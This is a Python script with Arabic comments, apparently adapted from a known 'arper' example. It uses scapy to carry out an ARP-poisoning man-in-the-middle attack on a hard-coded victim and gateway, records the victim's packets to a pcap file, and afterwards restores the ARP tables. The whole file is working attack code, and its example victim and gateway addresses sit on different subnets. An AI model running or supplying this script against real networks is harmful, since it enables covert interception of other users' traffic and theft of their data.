from scapy.layers.l2 import *
from scapy.all import *
import threading
import sys 
import os
import signal
import time

def restore_target(gateway_ip, gateway_mac, target_ip, target_mac):
    print("[*] Restoring target...")
    # إعادة إرسال حزم ARP صحيحة للتأكد من أن كل جهاز يعرف العنوان MAC الصحيح
    send(ARP(op=2, psrc=gateway_ip, pdst=target_ip, hwdst="ff:ff:ff:ff:ff:ff", hwsrc=gateway_mac), count=5)
    send(ARP(op=2, psrc=target_ip, pdst=gateway_ip, hwdst="ff:ff:ff:ff:ff:ff", hwsrc=target_mac), count=5)
    os.kill(os.getpid(), signal.SIGINT)

def get_mac(ip_address):
    """الحصول على عنوان الـ MAC من خلال الـ IP"""
    responses, unanswered = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip_address), timeout=2, retry=10)
    for s, r in responses:
        return r[Ether].src
    return None

def poison_target(gateway_ip, gateway_mac, target_ip, target_mac):
    """الهجوم ARP Poisoning"""
    poison_target = ARP()
    poison_target.op = 2
    poison_target.psrc = gateway_ip
    poison_target.pdst = target_ip
    poison_target.hwdst = target_mac
    
    poison_gateway = ARP()
    poison_gateway.op = 2
    poison_gateway.psrc = target_ip
    poison_gateway.pdst = gateway_ip
    poison_gateway.hwdst = gateway_mac

    print("[*] Beginning the ARP poison. [CTRL-C to stop]")
    
    while True:
        try:
            # إرسال الحزم المسممة
            send(poison_target)
            send(poison_gateway)
            time.sleep(2)
        except KeyboardInterrupt:
            restore_target(gateway_ip, gateway_mac, target_ip, target_mac)
            break

    print("[*] ARP poison attack finished.")

interface = "en1"  # واجهة الشبكة المستخدمة
target_ip = "172.16.1.71"  # عنوان الـ IP للضحية
gateway_ip = "192.168.1.1"  # عنوان الـ IP للراوتر (البوابة)
packet_count = 1000  # عدد الحزم الملتقطة

conf.iface = interface
conf.verb = 0

print(f"[*] setting up {interface} ")

# الحصول على عنوان الـ MAC للراوتر
gateway_mac = get_mac(gateway_ip)

if gateway_mac is None:
    print(f"[*] failed to get gateway mac")
else:
    print(f"[*] Gateway {gateway_ip} is at {gateway_mac}")

# الحصول على عنوان الـ MAC للضحية
target_mac = get_mac(target_ip)

if target_mac is None:
    print(f"[*] failed to get target mac")
else:
    print(f"[*] Target {target_ip} is at {target_mac}")

# إنشاء thread لبدء الهجوم
poison_thread = threading.Thread(target=poison_target, args=(gateway_ip, gateway_mac, target_ip, target_mac))
poison_thread.start()

try:
    print(f"[*] Starting sniffer for {packet_count} packets")
    bpf_filter = f"ip host {target_ip}"
    
    # التقاط الحزم
    packets = sniff(count=packet_count, filter=bpf_filter, iface=interface)
    
    # حفظ الحزم في ملف
    wrpcap('arper.pcap', packets)
    
    # استعادة الوضع الطبيعي
    restore_target(gateway_ip, gateway_mac, target_ip, target_mac)

except KeyboardInterrupt:
    restore_target(gateway_ip, gateway_mac, target_ip, target_mac)
    sys.exit(0)

